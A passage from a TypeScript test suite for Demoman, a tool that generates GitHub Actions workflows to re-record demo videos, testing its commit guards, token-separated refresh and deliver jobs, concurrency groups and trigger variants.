      expect(all[1]).toContain(`SHA: ${expr(sha)}`);
      for (const later of all.slice(2))
        expect(later, later).toContain(ifOf(later));
      // The sha reaches the script through env, never interpolated into it.
      expect(all[1]?.split("run: |")[1]).not.toContain("${{");
    });
  }

  it("outputs skip for the refresh PR's merge commit and a marked commit, not an ordinary one", () => {
    const script = (push.split("id: guard")[1]?.split("run: |\n")[1] ?? "")
      .split("\n      - ")[0]
      ?.split("\n")
      .map((l) => l.slice(10))
      .join("\n");
    expect(script).toContain("GITHUB_OUTPUT");
    const dir = mkdtempSync(join(tmpdir(), "guard-"));
    const git = (...a: string[]) =>
      execFileSync("git", ["-C", dir, ...a], { encoding: "utf8" });
    git("init", "-q");
    const answer = (message: string): string => {
      git(
        "-c",
        "user.name=t",
        "-c",
        "user.email=t@t",
        "commit",
        "-q",
        "--allow-empty",
        "-m",
        message,
      );
      const out = join(dir, "out.txt");
      writeFileSync(out, "");
      execFileSync("bash", ["-c", script ?? ""], {
        cwd: dir,
        env: { ...process.env, SHA: "HEAD", GITHUB_OUTPUT: out },
      });
      return readFileSync(out, "utf8");
    };
    expect(answer("Merge pull request #7 from acme/demoman/refresh")).toBe(
      "skip=true\n",
    );
    expect(answer("Refresh the demo\n\n[skip demoman]")).toBe("skip=true\n");
    expect(answer("Fix the invoice filter")).toBe("");
    // A squash merge of the refresh PR, as each of GitHub's squash
    // messages writes it: the PR title alone, or with its description.
    expect(answer("Refresh demo videos (#12)")).toBe("skip=true\n");
    expect(
      answer(
        "Refresh demo videos (#12)\n\nDemoman filmed the kept flows again and replaced 1.",
      ),
    ).toBe("skip=true\n");
    expect(answer("Refresh demo videos for the new nav")).toBe("");
  });

  it("keeps the push job's own guard", () => {
    expect(push).toContain("github.actor != 'github-actions[bot]'");
  });
});

// A deployment or release checks out a sha or tag that may be on any branch,
// or a fork's: refreshing it would run that commit's app.json with secrets
// and open its branch into main.
describe("the default-branch guard", () => {
  const release = ciWorkflow({
    version: "0.2.0",
    trigger: "release",
    route: "pr",
  });
  const steps = (y: string) =>
    y
      .slice(y.indexOf("    steps:\n") + 11, y.indexOf("\n  deliver:\n"))
      .split(/\n(?= {6}- )/)
      .filter((b) => b.startsWith("      - "));
  const scriptOf = (step: string) =>
    (step.split("run: |\n")[1] ?? "")
      .split("\n")
      .map((l) => l.slice(10))
      .join("\n");

  for (const [name, y] of [
    ["deployment", deploy],
    ["release", release],
  ] as const) {
    it(`${name}: the step after the checkout skips the rest unless the commit is on the default branch`, () => {
      const all = steps(y);
      expect(all[0]).toContain("actions/checkout@v4");
      expect(all[1]).toContain("id: guard");
      expect(all[1]).toContain(
        `DEFAULT_BRANCH: ${expr("github.event.repository.default_branch")}`,
      );
      expect(scriptOf(all[1] ?? "")).toContain(
        'git merge-base --is-ancestor "$SHA" "origin/$DEFAULT_BRANCH"',
      );
      // deliver delivers to the branch this step checked, never asks again.
      const deliver = y.slice(
        y.indexOf("\n  deliver:\n"),
        y.indexOf("\n  check:\n"),
      );
      expect(deliver).toContain(
        `DEMOMAN_DEFAULT_BRANCH: ${expr("github.event.repository.default_branch")}`,
      );
      expect(all.length).toBeGreaterThan(4);
      for (const later of all.slice(2))
        expect(later, later).toContain(ifOf(later));
    });
  }

  it("is not in the self-check, the push or the daily job", () => {
    for (const y of [
      push,
      ciWorkflow({ version: "0.2.0", trigger: "daily", route: "pr" }),
    ]) {
      expect(y).not.toContain("DEFAULT_BRANCH");
    }
    const check = deploy.slice(deploy.indexOf("\n  check:\n"));
    expect(check).not.toContain("DEFAULT_BRANCH");
  });

  it("skips a commit off the default branch and says so; fails on a ref it cannot read", () => {
    const step = steps(deploy)[1] ?? "";
    const script = scriptOf(step);
    const dir = mkdtempSync(join(tmpdir(), "on-default-"));
    const git = (...a: string[]) =>
      execFileSync("git", ["-C", dir, ...a], { encoding: "utf8" }).trim();
    const commit = (m: string) =>
      git(
        "-c",
        "user.name=t",
        "-c",
        "user.email=t@t",
        "commit",
        "-q",
        "--allow-empty",
        "-m",
        m,
      );
    git("init", "-q", "-b", "main");
    commit("Fix the invoice filter");
    git("update-ref", "refs/remotes/origin/main", "HEAD");
    const onMain = git("rev-parse", "HEAD");
    git("checkout", "-q", "-b", "feature");
    commit("Feature work");
    const onFeature = git("rev-parse", "HEAD");
    const answer = (sha: string) => {
      const out = join(dir, "out.txt");
      writeFileSync(out, "");
      // GitHub runs a step's script under bash -e.
      const r = spawnSync("bash", ["-e", "-c", script], {
        cwd: dir,
        encoding: "utf8",
        env: {
          ...process.env,
          SHA: sha,
          DEFAULT_BRANCH: "main",
          GITHUB_OUTPUT: out,
        },
      });
      return { code: r.status, out: readFileSync(out, "utf8"), log: r.stdout };
    };
    expect(answer(onMain)).toEqual({ code: 0, out: "", log: "" });
    const off = answer(onFeature);
    expect(off.code).toBe(0);
    expect(off.out).toBe("skip=true\n");
    expect(off.log).toContain("is not on main");
    // A green run that refreshed nothing says so on its summary.
    expect(off.log).toMatch(/^::notice::/m);
    const bad = answer("0".repeat(40));
    expect(bad.code).not.toBe(0);
    expect(bad.out).toBe("");
    expect(bad.log).toContain("::error::");
  });
});

// The write token never shares a job with the app: refresh runs the app
// read-only and hands off an artifact; deliver, which can push and open
// pull requests, runs nothing of the app's.
describe("refresh hands off; a job that never runs the app delivers", () => {
  type Step = {
    name?: string;
    id?: string;
    uses?: string;
    if?: string;
    run?: string;
    env?: Record<string, string>;
    with?: Record<string, unknown>;
  };
  type Job = {
    needs?: string;
    if?: string;
    permissions?: Record<string, string>;
    concurrency?: unknown;
    outputs?: Record<string, string>;
    steps: Step[];
  };
  const jobs = (y: string) => parse(y).jobs as Record<string, Job>;
  const byId = (j: Job | undefined, id: string) =>
    j?.steps.find((s) => s.id === id);
  const recordsAt = (y: string) =>
    y.includes("  release:\n") || y.includes("  deployment_status:\n");
  const routeMain = ciWorkflow({
    version: "0.2.0",
    trigger: "push",
    route: "main",
  });

  it("covers every trigger, with and without app and artifact", () => {
    expect(every).toHaveLength(5 * 2 * 2);
  });

  // Review Focus 4: red on `success()` (a failed flow would deliver none
  // of the rest) or `always()` (a cancelled run would still deliver).
  it("delivers after refresh unless cancelled, and only on a hand-off", () => {
    for (const y of every) {
      const { refresh, deliver } = jobs(y);
      expect(deliver?.needs).toBe("refresh");
      expect(deliver?.if).toBe(
        expr("!cancelled() && needs.refresh.outputs.handoff == 'true'"),
      );
      expect(refresh?.outputs).toEqual({
        handoff: expr("steps.ready.outputs.ready"),
      });
    }
  });

  it("gives write permission to the deliver job alone", () => {
    for (const y of every) {
      const { refresh, deliver } = jobs(y);
      expect(Object.values(refresh?.permissions ?? {})).not.toContain("write");
      expect(refresh?.permissions?.contents).toBe("read");
      expect(deliver?.permissions).toEqual({
        contents: "write",
        "pull-requests": "write",
      });
    }
  });

  // Red when deliver restores a cache the refresh job could write, or runs
  // any part of the app's setup.
  it("the deliver job checks out, sets up node, downloads the hand-off and delivers: nothing else", () => {
    const absent = [
      "services",
      "actions/cache",
      "corepack",
      "setup-bun",
      "setup --browser-only",
      "apt-get",
      "DEMOMAN_SECRET_",
    ];
    // Premise: the refresh job of an app with bun, services and secrets has
    // every one of them, so their absence below is the deliver job's own.
    const bunApp = ciWorkflow({
      version: "0.2.0",
      trigger: "push",
      route: "pr",
      app: { ...app, start: "bun run dev" },
      secrets,
    });
    for (const a of absent)
      expect(stringify(jobs(bunApp).refresh), a).toContain(a);
    for (const y of [...every, bunApp, routeMain]) {
      const deliver = jobs(y).deliver;
      // No container, defaults, env or extra run step can join it unseen.
      expect(Object.keys(deliver ?? {})).toEqual([
        "needs",
        "if",
        "runs-on",
        "permissions",
        "steps",
      ]);
      expect(deliver?.steps).toHaveLength(4);
      expect(deliver?.steps.map((s) => s.uses).filter(Boolean)).toEqual([
        "actions/checkout@v4",
        "actions/setup-node@49933ea5288caeca8642d1e84afbd3f7d6820020",
        "actions/download-artifact@v4",
      ]);
      const text = stringify(deliver);
      for (const a of absent) expect(text, a).not.toContain(a);
      expect(
        deliver?.steps.find((s) => s.uses === "actions/download-artifact@v4")
          ?.with,
      ).toEqual({ name: "demoman-handoff", path: "demoman-handoff" });
      const step = deliver?.steps.find(
        (s) => s.name === "Deliver what the refresh changed",
      );
      expect(step?.run).toBe(
        `npx --prefix ~/ -y demoman@0.2.0 deliver ${y === routeMain ? "main" : "pr"} demoman-handoff`,
      );
    }
  });

  // Red when the app's refresh step keeps the token, or deliver loses it.
  it("the token and the default branch are the deliver step's, not the refresh's", () => {
    for (const y of [...every, routeMain]) {
      const { refresh, deliver } = jobs(y);
      const mine = byId(refresh, "refresh");
      expect(mine?.name).toBe("Refresh the repo's flows");
      expect(mine?.run).toContain(" refresh --hand-off demoman-handoff");
      expect(mine?.run).not.toContain("--deliver");
      expect(mine?.env?.GH_TOKEN).toBeUndefined();
      expect(mine?.env?.DEMOMAN_DEFAULT_BRANCH).toBeUndefined();
      const step = deliver?.steps.find(
        (s) => s.name === "Deliver what the refresh changed",
      );
      expect(step?.env).toEqual({
        GH_TOKEN: expr("github.token"),
        ...(recordsAt(y)
          ? {
              DEMOMAN_DEFAULT_BRANCH: expr(
                "github.event.repository.default_branch",
              ),
            }
          : {}),
      });
      // Both check out the same commit: the deployed sha, the released tag.
      const checkout = (j: Job | undefined) =>
        j?.steps.find((s) => s.uses === "actions/checkout@v4")?.with;
      expect(checkout(deliver)?.ref).toBe(checkout(refresh)?.ref);
      expect(checkout(deliver)).toMatchObject({
        "fetch-depth": 0,
        lfs: true,
        "persist-credentials": false,
      });
    }
    // Premise: the triggers that record at a commit name it.
    expect(
      jobs(deploy).deliver?.steps[0]?.with?.ref,
      "premise: a deployment checks out its sha",
    ).toBe(expr("github.event.deployment.sha"));
    expect(jobs(releaseY).deliver?.steps[0]?.with?.ref).toBe(
      expr("github.event.release.tag_name"),
    );
  });

  // Review Focus 3: red when an upload can leave out the dot-files, carry
  // nothing and still pass, or outlive the run's re-run window.
  it("hands off through an upload that cannot quietly carry less, then says ready", () => {
    for (const y of every) {
      const { refresh } = jobs(y);
      const skip = y.includes("id: guard")
        ? " && steps.guard.outputs.skip != 'true'"
        : y.includes("id: fresh")
          ? " && steps.fresh.outputs.skip != 'true'"
          : "";
      const handoff = byId(refresh, "handoff");
      expect(handoff?.name).toBe("Hand off to the deliver job");
      expect(handoff?.if).toBe(expr(`!cancelled()${skip}`));
      // The outcome reaches the shell through env, never interpolated.
      expect(handoff?.env).toEqual({
        REFRESH_OUTCOME: expr("steps.refresh.outcome"),
      });
      expect(handoff?.run?.trim()).toBe(HANDOFF_SCRIPT);
      const upload = byId(refresh, "upload");
      expect(upload?.uses).toBe("actions/upload-artifact@v4");
      // !cancelled(): a red refresh (a flow failed) still hands off the rest.
      expect(upload?.if).toBe(
        expr("!cancelled() && steps.handoff.outputs.present == 'true'"),
      );
      expect(upload?.with).toEqual({
        name: "demoman-handoff",
        path: "demoman-handoff",
        "include-hidden-files": true,
        "if-no-files-found": "error",
        "retention-days": 3,
      });
      const ready = refresh?.steps.at(-1);
      expect(ready?.id).toBe("ready");
      expect(ready?.if).toBe(
        expr("!cancelled() && steps.upload.outcome == 'success'"),
      );
      expect(ready?.run).toBe('echo "ready=true" >> "$GITHUB_OUTPUT"');
      const ids = refresh?.steps.map((s) => s.id);
      expect(ids?.indexOf("refresh")).toBeLessThan(
        ids?.indexOf("handoff") ?? -1,
      );
      expect(ids?.indexOf("handoff")).toBeLessThan(
        ids?.indexOf("upload") ?? -1,
      );
    }
  });

  // Review Focus 1: the three things the hand-off step can find.
  describe("the hand-off step", () => {
    /** Under sh -e, and bash -eo pipefail as Actions runs it: both agree. */
    const run = (o: { file: boolean; outcome: string }) => {
      const [sh, bash] = [
        ["sh", "-e"],
        ["bash", "-eo", "pipefail"],
      ].map(([cmd, ...flags]) => once(o, cmd ?? "", flags));
      expect(sh).toEqual(bash);
      return bash as ReturnType<typeof once>;
    };
    const once = (
      o: { file: boolean; outcome: string },
      cmd: string,
      flags: string[],
    ) => {
      const dir = mkdtempSync(join(tmpdir(), "handoff-"));
      if (o.file) {
        mkdirSync(join(dir, "demoman-handoff"));
        writeFileSync(join(dir, "demoman-handoff/handoff.json"), "{}");
      }
      const out = join(dir, "out");
      writeFileSync(out, "");
      const r = spawnSync(cmd, [...flags, "-c", HANDOFF_SCRIPT], {
        cwd: dir,
        encoding: "utf8",
        env: {
          ...process.env,
          GITHUB_OUTPUT: out,
          REFRESH_OUTCOME: o.outcome,
        },
      });
      return {
        status: r.status,
        said: r.stdout + r.stderr,
        out: readFileSync(out, "utf8"),
      };
    };
    it("a hand-off there is present, whatever refresh's outcome", () => {
      for (const outcome of ["success", "failure"]) {
        const r = run({ file: true, outcome });
        expect(r.status, r.said).toBe(0);
        expect(r.out).toBe("present=true\n");
      }
    });
    it("none after a green refresh is a defect, said as one", () => {
      const r = run({ file: false, outcome: "success" });
      expect(r.status).toBe(1);
      expect(r.out).toBe("");
      expect(r.said).toContain(
        "::error::refresh exited 0 but wrote no hand-off, so nothing can be delivered",
      );
    });
    it("none after a red refresh says nothing is delivered, and leaves the run red as it is", () => {
      for (const outcome of ["failure", "skipped"]) {
        const r = run({ file: false, outcome });
        expect(r.status, r.said).toBe(0);
        expect(r.out).toBe("");
        expect(r.said).toMatch(/^::notice::.*stopped before handing off/m);
        expect(r.said).toContain("nothing is delivered");
      }
    });
  });
});

const OFF_BRANCH_IDLES =
  "(github.event_name != 'workflow_dispatch' || github.ref_name == 'main')";

describe("the workflow's shape", () => {
  // Review Focus 6: red when either job keeps a group of its own, where a
  // newer run's refresh could land between an older run's two jobs.
  it("serialises whole runs: one group for the workflow, none for a job", () => {
    const check =
      "github.event_name == 'pull_request' && format('demoman-check-{0}', github.ref) || ";
    const idle =
      " && 'demoman-refresh' || format('demoman-idle-{0}', github.run_id)";
    let guarded = 0;
    let byHand = 0;
    for (const y of every) {
      // The refresh job's own guard, the one source the group reads.
      const guard =
        /^\$\{\{ github\.event_name != 'pull_request' && (\(.+\)) \}\}$/.exec(
          parse(y).jobs.refresh.if,
        )?.[1];
      if (guard !== undefined) guarded++;
      // A run by hand off the watched branch is refused by its first step.
      const hand =
        "workflow_dispatch" in parse(y).on ? OFF_BRANCH_IDLES : undefined;
      if (hand !== undefined) byHand++;
      const refreshes = [guard, hand].filter((c) => c !== undefined);
      expect(parse(y).concurrency).toEqual({
        group: expr(
          `${check}${refreshes.length === 0 ? "'demoman-refresh'" : `${refreshes.join(" && ")}${idle}`}`,
        ),
        "cancel-in-progress": expr("github.event_name == 'pull_request'"),
      });
      for (const [name, job] of Object.entries(
        parse(y).jobs as Record<string, { concurrency?: unknown }>,
      ))
        expect(job.concurrency, name).toBeUndefined();
    }
    // Premise: push and deployment, 4 variants each, have a guard; push,
    // daily and manual, 4 each, run by hand.
    expect(guarded).toBe(8);
    expect(byHand).toBe(12);
  });
  // Important 1 of the review: red when a run the refresh job skips (a
  // preview's deployment status, Demoman's own push) can take the
  // refresh group, where it replaces a pending run that would refresh.
  it("a run that will not refresh queues in a group of its own", () => {
    const check =
      "github.event_name == 'pull_request' && format('demoman-check-{0}', github.ref) || ";
    const idle =
      " && 'demoman-refresh' || format('demoman-idle-{0}', github.run_id)";
    expect(parse(push).concurrency.group).toBe(
      expr(
        `${check}(!contains(github.event.head_commit.message, '[skip demoman]') && github.actor != 'github-actions[bot]') && ${OFF_BRANCH_IDLES}${idle}`,
      ),
    );
    expect(parse(deploy).concurrency.group).toBe(
      expr(
        `${check}(github.event.deployment_status.state == 'success' && github.event.deployment.environment == 'Production')${idle}`,
      ),
    );
    // A release always refreshes.
    expect(parse(releaseY).concurrency.group).toBe(
      expr(`${check}'demoman-refresh'`),
    );
    // A daily or manual run refreshes unless it was started by hand off the
    // watched branch, which its first step refuses.
    for (const y of [
      dailyY,
      ciWorkflow({ version: "0.2.0", trigger: "manual", route: "pr" }),
    ])
      expect(parse(y).concurrency.group).toBe(
        expr(`${check}${OFF_BRANCH_IDLES}${idle}`),
      );
    const master = ciWorkflow({
      version: "0.2.0",
      trigger: "daily",
      route: "pr",
      branch: "master",
    });
    expect(parse(master).concurrency.group).toContain(
      "github.ref_name == 'master'",
    );
  });
  it("watches the branch it is given, main by default", () => {
    expect(push).toContain("branches: [main]");
    const m = ciWorkflow({
      version: "0.2.0",
      trigger: "push",
      route: "pr",
      branch: "master",
    });
    expect(m).toContain("branches: [master]");
  });
  it("refuses the main route on a deployment", () => {
    expect(() =>
      ciWorkflow({
        version: "0.2.0",
        trigger: { deployment: "P" },
        route: "main",
      }),
    ).toThrow(/not a branch/);
  });
});

describe("release and daily triggers", () => {
  const release = ciWorkflow({
    version: "0.2.0",
    trigger: "release",
    route: "pr",
  });
  const daily = ciWorkflow({ version: "0.2.0", trigger: "daily", route: "pr" });

  it("records a published release at its tag", () => {
    expect(release).toContain("on:\n  release:\n    types: [published]\n");
    expect(release).toContain(`ref: ${expr("github.event.release.tag_name")}`);
    expect(release).not.toContain("push:");
  });

  it("records once a day on the branch it watches, or when run by hand there", () => {
    expect(daily).toContain(
      'on:\n  schedule:\n    - cron: "17 6 * * *"\n  workflow_dispatch:\n',
    );
    // The schedule runs on the default branch: the checkout names no ref.
    expect(lines(daily).filter((l) => l.trim().startsWith("ref:"))).toEqual([]);
  });

  it("guards neither with the loop guard, which only a push can trip", () => {
    for (const y of [release, daily]) {
      expect(y).not.toContain("Demoman's own");
      expect(y).not.toContain("[skip demoman]");
    }
    // The release's only guard is the default-branch one.
    expect(daily).not.toContain("steps.guard");
    expect(release).toContain("Skip commits off the default branch\n");
    // Only the pull_request exclusion conditions either job: a manual run
    // off the branch is refused by a step, not skipped.
    for (const y of [release, daily])
      expect(parse(y).jobs.refresh.if).toBe(
        expr("github.event_name != 'pull_request'"),
      );
    // Premise: the push workflow still has it.
    expect(push).toContain("Skip Demoman's own commits");
  });

  it("refuses the main route on a release, which checks out a tag", () => {
    expect(() =>
      ciWorkflow({ version: "0.2.0", trigger: "release", route: "main" }),
    ).toThrow(
      "--route main cannot go with a release trigger: the released commit is a tag, not a branch, so the refresh cannot commit on main from it. Use --route pr there, or a daily, push or manual trigger.",
    );
    expect(() =>
      ciWorkflow({ version: "0.2.0", trigger: "daily", route: "main" }),
    ).not.toThrow();
  });
});

// A workflow that never runs on its own.
describe("the manual trigger", () => {
  const manual = ciWorkflow({
    version: "0.2.0",
    trigger: "manual",
    route: "pr",
  });

  // Red when manual also runs on a schedule, a push or a release.
  it("runs only by hand, and on the setup pull request's self-check", () => {
    expect(manual).toContain(
      'on:\n  workflow_dispatch:\n  pull_request:\n    paths: [".github/workflows/demoman.yml", ".demoman/**"]\n# One group',
    );
    expect(Object.keys(parse(manual).on)).toEqual([
      "workflow_dispatch",
      "pull_request",
    ]);
    expect(parse(manual).jobs.check).toBeDefined();
  });

  // Red when a run started on another branch records it (the step is dropped),
  // or is skipped in silence (the job's `if` refuses it, so GitHub shows a run
  // that did nothing and says nothing).
  it("fails a run started off the branch it watches, and says why", () => {
    const m = ciWorkflow({
      version: "0.2.0",
      trigger: "manual",
      route: "pr",
      branch: "trunk",
    });
    // The job starts on any branch; its first step, before the checkout, refuses.
    expect(parse(m).jobs.refresh.if).toBe(
      expr("github.event_name != 'pull_request'"),
    );
    const [first, second] = parse(m).jobs.refresh.steps;
    expect(first.if).toBe(
      expr(
        "github.event_name == 'workflow_dispatch' && github.ref_name != 'trunk'",
      ),
    );
    expect(second.uses).toBe("actions/checkout@v4");
    const r = spawnSync("bash", ["-e", "-c", first.run], {
      encoding: "utf8",
      env: { ...process.env, GITHUB_REF_NAME: "feature-x" },
    });
    expect(r.status).toBe(1);
    expect(r.stdout).toContain(
      "::error::This workflow records trunk only, and this run was started on feature-x, so nothing was recorded. Run it again from trunk",
    );
    // The self-check runs on pull requests only and never carries it.
    expect(JSON.stringify(parse(m).jobs.check)).not.toContain("run by hand");
    expect(parse(manual).jobs.refresh.steps[0].name).toBe(
      "A run by hand records main only",
    );
  });

  // Red when daily's "nothing new" check or a guard is emitted for manual:
  // someone asked for this run, so it always records.
  it("always refreshes: no freshness check and no guard", () => {
    // Premise: daily has the check this asserts is absent.
    expect(dailyY).toContain("id: fresh");
    for (const y of [
      manual,
      ciWorkflow({
        version: "0.2.0",
        trigger: "manual",
        route: "pr",
        artifact: true,
      }),
    ]) {
      expect(y).not.toContain("id: fresh");
      expect(y).not.toContain("refresh --check");
      expect(y).not.toContain("id: guard");
      expect(y).not.toMatch(/steps\.(guard|fresh)\b/);
    }
  });

  it("can commit on main", () => {
    expect(
      ciWorkflow({ version: "0.2.0", trigger: "manual", route: "main" }),
    ).toContain(" deliver main demoman-handoff\n");
  });
});

describe("the daily run stops early when nothing is new", () => {
  const daily = (artifact: boolean) =>
    ciWorkflow({
      version: "0.2.0",
      trigger: "daily",
      route: "pr",
      ...(artifact ? { artifact: true } : {}),
    });
  const names = (y: string) =>
    lines(y)
      .filter(
        (l) => l.startsWith("      - name:") || l.startsWith("      - uses:"),
      )
      .map((l) => l.trim());
  const at = (y: string, name: string) =>
    names(y).findIndex((n) => n.includes(name));

  it("checks before Chromium and the app, after the last run's videos are fetched", () => {
    for (const y of [daily(false), daily(true)]) {
      const check = at(y, "Anything new since the last refresh?");
      expect(check, names(y).join("\n")).toBeGreaterThan(
        at(y, "actions/setup-node"),
      );
      expect(check).toBeLessThan(at(y, "Install Chromium"));
      expect(check).toBeLessThan(at(y, "Refresh the repo's flows"));
      expect(y.indexOf("id: fresh")).toBeLessThan(
        y.indexOf("Refresh the repo's flows"),
      );
    }
    const a = daily(true);
    expect(at(a, "Fetch the last run's videos")).toBeLessThan(
      at(a, "Anything new since the last refresh?"),
    );
  });

  it("runs the check with the fetched receipts, and stops only on its 3", () => {
    expect(daily(true)).toContain(
      "if npx --prefix ~/ -y demoman@0.2.0 refresh --check --previous demoman-out $since; then",
    );
    expect(daily(false)).toContain(
      "if npx --prefix ~/ -y demoman@0.2.0 refresh --check $since; then",
    );
    const y = daily(false);
    expect(y).toContain('[ "$code" -eq 3 ] || exit "$code"');
    expect(y).toContain('echo "skip=true" >> "$GITHUB_OUTPUT"');
    expect(y).toContain(
      `echo "Nothing but the refresh's own files changed since each repo flow was last recorded or refreshed; nothing to refresh."`,
    );
  });

  it("anchors on this workflow's own last successful scheduled run, an ancestor of HEAD", () => {
    const y = daily(false);
    expect(y).toContain("actions: read");
    expect(y).toContain("runs?status=success&per_page=100");
    expect(y).toContain(
      '(.event == "schedule" or .event == "workflow_dispatch")',
    );
    expect(y).toContain(
      'select(((.path // "") | startswith($ENV.WF)) and (.event == "schedule" or .event == "workflow_dispatch") and .head_repository.id == .repository.id)',
    );
    expect(y).toContain('git merge-base --is-ancestor "$s" HEAD');
    expect(y).toContain('since="--since $s"');
    // A listing that fails is said, and the check judges by the receipts.
    expect(y).toContain(
      "::warning::This workflow's earlier runs could not be listed, so each flow is judged by its receipt.",
    );
    expect(y).toContain(`GH_TOKEN: ${expr("github.token")}`);
  });

  it("skips every step after the check when it says so", () => {
    const y = daily(true);
    const refreshJob = lines(y.slice(0, y.indexOf("\n  deliver:\n")));
    // From the line after the check's own condition (a manual run skips the
    // check itself, so it never skips what follows).
    const after = refreshJob.slice(
      refreshJob.findIndex((l) => l.includes("id: fresh")) + 2,
    );
    const conds = after.filter((l) => l.trim().startsWith("if: ${{"));
    expect(conds.length).toBeGreaterThanOrEqual(5);
    // The hand-off's upload and ready run on its output: the hand-off
    // itself is conditioned on the check, so neither runs without it.
    const onHandoff = [
      `        if: ${expr("!cancelled() && steps.handoff.outputs.present == 'true'")}`,
      `        if: ${expr("!cancelled() && steps.upload.outcome == 'success'")}`,
    ];
    expect(conds.slice(-2)).toEqual(onHandoff);
    for (const c of conds.slice(0, -2))
      expect(c).toContain("steps.fresh.outputs.skip != 'true'");
  });

  it("is the daily run's alone: every other trigger records regardless", () => {
    for (const t of ["push", "release", { deployment: "P" }] as const)
      expect(
        ciWorkflow({
          version: "0.2.0",
          trigger: t,
          route: "pr",
          artifact: true,
        }),
      ).not.toContain("refresh --check");
  });
});

describe("ciSetup", () => {
  const SECRET = "sk_live_terminal-door-secret-42";
  const checkApp: AppSpec = {
    appVersion: 1,
    install: ["npm ci"],
    start: "npm start",
    url: "http://127.0.0.1:3999/",
    timeoutSeconds: 60,
    env: {},
    secrets: [],
    services: {},
  };
  /** A repo with one kept flow and, unless `appJson` is false, app.json. */
  function repoDir(o: { appJson?: boolean; envFile?: string } = {}): string {
    const root = mkdtempSync(join(tmpdir(), "demoman-ci-door-"));
    mkdirSync(join(root, ".demoman", "flows"), { recursive: true });
    writeFileSync(
      join(root, ".demoman", "flows", "checkout.json"),
      JSON.stringify({
        keptVersion: 2,
        flow: randomUUID(),
        deliver: "files",
        name: "Checkout",
        script: {
          scriptVersion: 1,
          name: "Checkout",
          target: "http://127.0.0.1:3999/",
          viewport: { width: 1280, height: 800 },
          steps: [{ do: "waitForLoad" }],
        },
        scale: 1,
        logo: null,
        wallpaper: null,
        outputs: [
          { path: "o.mp4", fileType: "mp4", aspect: "16:9", quality: "share" },
        ],
        report: null,
      }),
    );
    if (o.appJson !== false)
      writeFileSync(join(root, ".demoman", "app.json"), serializeApp(checkApp));
    if (o.envFile !== undefined) writeFileSync(join(root, ".env"), o.envFile);
    return root;
  }
  const passedCheck: Verified = {
    passed: true,
    flow: "Checkout",
    outcome: "unchanged",
    recordSeconds: 8,
    appSeconds: 3,
    lines: [],
  };
  const passedRun: Watched = {
    passed: {
      runUrl: "https://github.com/o/r/actions/runs/9",
      artifactUrl: "https://github.com/o/r/actions/runs/9#artifacts",
      lines: [],
    },
  };
  /** Every question answered by `answers`; one not given fails the test. */
  function asker(answers: Partial<CiAsk>) {
    const asked: Array<[string, unknown[]]> = [];
    const ask = Object.fromEntries(
      (
        [
          "trigger",
          "route",
          "appHole",
          "secret",
          "envFile",
          "confirm",
          "runCommands",
        ] as const
      ).map((k) => [
        k,
        async (...a: unknown[]) => {
          asked.push([k, a]);
          const f = answers[k] as ((...x: unknown[]) => unknown) | undefined;
          if (f === undefined) throw new Error(`asked ${k}`);
          return f(...a);
        },
      ]),
    ) as unknown as CiAsk;
    return { ask, asked };
  }
  function door(
    o: {
      root?: string;
      ask?: CiAsk | null;
      facts?: Partial<GithubFacts>;
      needed?: NeededSecret[];
      detected?: Awaited<ReturnType<CiDeps["detectApp"]>>;
      verify?: CiDeps["verifySetup"];
      watched?: Watched;
      /** Runs inside each readGithub. */
      onRead?: () => void;
      /** app.json is not the default branch's, as an agent's draft is,
       *  committed here or not. */
      draft?: boolean;
    } = {},
  ) {
    const root = o.root ?? repoDir();
    const said: string[] = [];
    const calls: string[] = [];
    const seen: {
      verify?: Parameters<CiDeps["verifySetup"]>;
      set?: Parameters<CiDeps["setSecrets"]>;
      pr?: Parameters<CiDeps["openSetupPr"]>[0];
    } = {};
    const sig: { interrupt: (() => void) | null; restored: number } = {
      interrupt: null,
      restored: 0,
    };
    const deps: Omit<CiDeps, "log" | "signal"> = {
      version: "0.9.0",
      env: {},
      git: async (args) =>
        args[0] === "ls-tree"
          ? { code: 0, stdout: "", stderr: "" }
          : args[0] === "show" &&
              // HEAD holds it either way: committed is not reviewed.
              (args[1] === "HEAD:.demoman/app.json" ||
                (args[1] === "origin/trunk:.demoman/app.json" &&
                  o.draft !== true))
            ? { code: 0, stdout: serializeApp(checkApp), stderr: "" }
            : { code: 128, stdout: "", stderr: "fatal: no such path" },
      readGithub: async () => {
        calls.push("readGithub");
        o.onRead?.();
        return {
          slug: "o/r",
          defaultBranch: "trunk",
          canPush: true,
          isAdmin: true,
          deployments: [],
          hasReleases: false,
          workflowOnDefault: false,
          setupBranch: null,
          remote: "origin",
          ...o.facts,
        };
      },
      detectApp: async () =>
        o.detected ?? { none: "nothing to propose from: looked nowhere" },
      neededSecrets: async () => ({ needed: o.needed ?? [] }),
      localValues: async (_root, needed) => ({
        values: new Map(),
        missing: needed.map((n) => n.name),
        tooShort: [],
      }),
      envFileValues,
      existingSecrets: async () => [],
      verifySetup: async (...a) => {
        calls.push("verifySetup");
        seen.verify = a;
        return o.verify ? o.verify(...a) : passedCheck;
      },
      setSecrets: async (...a) => {
        calls.push("setSecrets");
        seen.set = a;
        return { set: [...a[1].keys()], kept: [], failed: [] };
      },
      allowActionPullRequests: async () => {
        calls.push("allowActionPullRequests");
        return { kind: "turnedOn" };
      },
      openSetupPr: async (a) => {
        calls.push("openSetupPr");
        seen.pr = a;
        return {
          opened: {
            number: 7,
            url: "https://github.com/o/r/pull/7",
            branch: "demoman/setup",
            sha: "s1",
          },
        };
      },
      watchSetupRun: async () => {
        calls.push("watchSetupRun");
        return o.watched ?? passedRun;
      },
    };
    const io: CiIo = {
      ask: o.ask ?? null,
      root: async () => ({ root }),
      deps: () => deps,
      exists: (p) => existsSync(join(root, p)),
      onInterrupt: (h) => {
        sig.interrupt = h;
        return () => {
          sig.interrupt = null;
          sig.restored += 1;
        };
      },
      say: (l) => void said.push(l),
    };
    return { io, said, calls, seen, sig, root, deps };
  }
  const yes = ["--ci", "--yes"];
  const outward = ["allowActionPullRequests", "setSecrets", "openSetupPr"];

  it("with no terminal and no --yes, reads and writes nothing and names exactly the flags missing", async () => {
    // Red if ciSetup reads GitHub before refusing, or names a flag already given.
    const a = door();
    expect(await ciSetup(["--ci"], a.io)).toBe(1);
    expect(a.calls).toEqual([]);
    expect(a.said.join("\n")).toMatch(/--yes/);
    expect(a.said.join("\n")).toMatch(/--trigger/);
    expect(a.said.join("\n")).toMatch(/--route/);
    const b = door();
    expect(await ciSetup(["--ci", "--route", "pr"], b.io)).toBe(1);
    expect(b.said.join("\n")).toMatch(/--trigger/);
